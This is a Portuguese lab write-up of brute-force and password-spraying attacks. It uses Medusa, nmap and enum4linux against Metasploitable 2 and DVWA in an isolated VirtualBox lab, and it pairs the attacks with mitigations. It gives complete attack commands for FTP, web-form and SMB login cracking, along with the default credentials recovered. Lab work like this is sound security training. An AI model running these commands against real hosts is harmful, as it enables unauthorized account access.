# Auditoria de Credenciais e Força Bruta com Kali Linux e Medusa

> [!WARNING]
> **Aviso Ético e Legal:** Todos os testes documentados neste repositório foram realizados exclusivamente em um **ambiente de laboratório isolado** no VirtualBox, utilizando máquinas virtuais intencionalmente vulneráveis para fins educacionais.

## Sobre o Projeto

Este projeto documenta a simulação de ataques de força bruta e *password spraying* utilizando **Kali Linux** e a ferramenta **Medusa** contra o ambiente vulnerável **Metasploitable 2** e a aplicação web **DVWA**, além da análise das vulnerabilidades exploradas e recomendações de mitigação.

---

## Estrutura do Repositório

```text
.
├── README.md
├── wordlists/
│   ├── users.txt
│   └── passwords.txt
└── images/
    ├── 01-nmap-reconhecimento.png
    ├── 02-medusa-ftp.jpg
    ├── 03-dvwa-validacao.jpg
    ├── 04-medusa-dvwa.jpg
    └── 05-smb-enum-spraying.jpg
```

---

## Ambiente de Laboratório

| Máquina Virtual | Sistema / Função | Virtualizador | IP |
| :--- | :--- | :--- | :--- |
| **Atacante** | Kali Linux | Oracle VirtualBox | Rede interna |
| **Alvo** | Metasploitable 2 (`metasploitable.localdomain`) | Oracle VirtualBox | `192.168.1.3` |

### Reconhecimento Inicial (Ping e Nmap)

Teste de conectividade e mapeamento de portas e serviços ativos no alvo:

```bash
ping -c 4 192.168.1.3
sudo nmap -sS -sV -O -p- -T4 192.168.1.3
```

Principais serviços identificados para os testes:
- **21/tcp** — `ftp` (`vsftpd 2.3.4`)
- **80/tcp** — `http` (`Apache httpd 2.2.8` hospedando o DVWA)
- **139/tcp e 445/tcp** — `netbios-ssn` (`Samba smbd 3.X - 4.X`)

![Reconhecimento com Nmap](images/01-nmap-reconhecimento.png)

---

## Cenário 1: Força Bruta em FTP

### Execução com Medusa
Foram utilizadas listas reduzidas (`users.txt` e `passwords.txt`) no diretório `wordlists/` para testar combinações no serviço FTP:

```bash
medusa -h 192.168.1.3 -U users.txt -P passwords.txt -M ftp -t 4 -f
```

**Parâmetros:**
- `-h`: IP do alvo (`192.168.1.3`)
- `-U` / `-P`: *wordlists* de usuários e senhas
- `-M ftp`: módulo FTP do Medusa
- `-t 4`: 4 *threads* paralelas
- `-f`: interrompe após encontrar uma credencial válida

### Resultado
- **Credencial encontrada:** `msfadmin:msfadmin` (`[SUCCESS]`)

![Força Bruta em FTP](images/02-medusa-ftp.jpg)

---

## Cenário 2: Automação em Formulário Web (DVWA)

### Preparação e Contexto
O **DVWA** (*Damn Vulnerable Web Application*) foi acessado via navegador em `http://192.168.1.3/dvwa/`, com o nível de segurança configurado como `low` e captura do cookie de sessão (`PHPSESSID`) pelas ferramentas de desenvolvedor do navegador.

![Acesso e validação no DVWA](images/03-dvwa-validacao.jpg)

### Execução com Medusa
```bash
medusa -h 192.168.1.3 -u admin -P passwords.txt \
  -M web-form \
  -m FORM:"/dvwa/vulnerabilities/brute/" \
  -m FORM-DATA:"get?username=&password=&Login=Login" \
  -m CUSTOM-HEADER:"Cookie: PHPSESSID=<SEU_PHPSESSID>; security=low" \
  -m DENY-SIGNAL:"Username and/or password incorrect."
```

### Resultado e Validação
- **Credencial encontrada:** `admin:password` (`[SUCCESS]`)
- **Validação:** Acesso confirmado na área autenticada com a mensagem *"Welcome to the password protected area admin"*.

![Força Bruta no DVWA](images/04-medusa-dvwa.jpg)

---

## Cenário 3: Enumeração de Usuários e Password Spraying em SMB

### 1. Enumeração de Usuários
Utilizando o `enum4linux`, foi possível listar contas existentes no servidor Samba sem autenticação prévia:

```bash
enum4linux -U 192.168.1.3 | grep user:
```

Entre os usuários identificados: `user`, `root`, `postgres`, `msfadmin`, `service`, `tomcat55`, `ftp`, entre outros.

### 2. Password Spraying com Medusa
Em vez de testar muitas senhas em um único usuário (o que pode gerar bloqueio de conta), o *password spraying* testa uma única senha comum contra vários usuários:

```bash
medusa -h 192.168.1.3 -U users.txt -p "msfadmin" -M smbnt -t 4
```

### Resultado e Validação
- **Credencial encontrada:** `msfadmin:msfadmin` (`[SUCCESS (ADMIN$ - Access Allowed)]`)
- **Validação de acesso com `smbclient`:**
  ```bash
  smbclient -L //192.168.1.3 -U msfadmin
  ```
  Compartilhamentos listados após autenticação: `print$`, `tmp`, `opt`, `IPC$`, `ADMIN$` e `msfadmin` (com suporte legado a SMB1).

![Enumeração e Password Spraying SMB](images/05-smb-enum-spraying.jpg)

---

## Medidas de Mitigação e Prevenção

| Serviço / Vetor | Risco Identificado | Recomendações de Mitigação |
| :--- | :--- | :--- |
| **FTP** | Credenciais padrão/fracas, ausência de limite de tentativas e tráfego em texto claro | Migrar para **SFTP** ou **FTPS**; usar `fail2ban` / *rate limiting*; desativar contas padrão e exigir autenticação por chave ou senhas fortes. |
| **Aplicação Web (DVWA)** | Ausência de bloqueio após falhas, falta de proteção anti-automação e ausência de MFA | Implementar bloqueio temporário / atraso progressivo (*throttling*), **CAPTCHA**, **MFA** (autenticação multifator) e tokens anti-CSRF. |
| **SMB** | Enumeração anônima de usuários habilitada, suporte a SMB1 e senhas triviais | Desabilitar *null sessions* (acesso anônimo) e versões legadas como **SMBv1**; configurar política de **Account Lockout**; impor complexidade de senhas; restringir portas 139/445 no firewall. |

---

## Aprendizados

- A fase de **reconhecimento** (`nmap` e `enum4linux`) é essencial para identificar serviços expostos e usuários válidos antes de testar credenciais.
- Em aplicações web autenticadas, o envio correto de parâmetros HTTP e cookies de sessão (`PHPSESSID`) é determinante para o funcionamento da automação.
- O **password spraying** é uma técnica eficiente contra políticas fracas de senha porque evita disparar bloqueios por múltiplas tentativas no mesmo usuário.
- Pequenas configurações defensivas (como desabilitar enumeração anônima, limitar tentativas e exigir MFA) inviabilizam a maioria dos ataques automatizados simples.
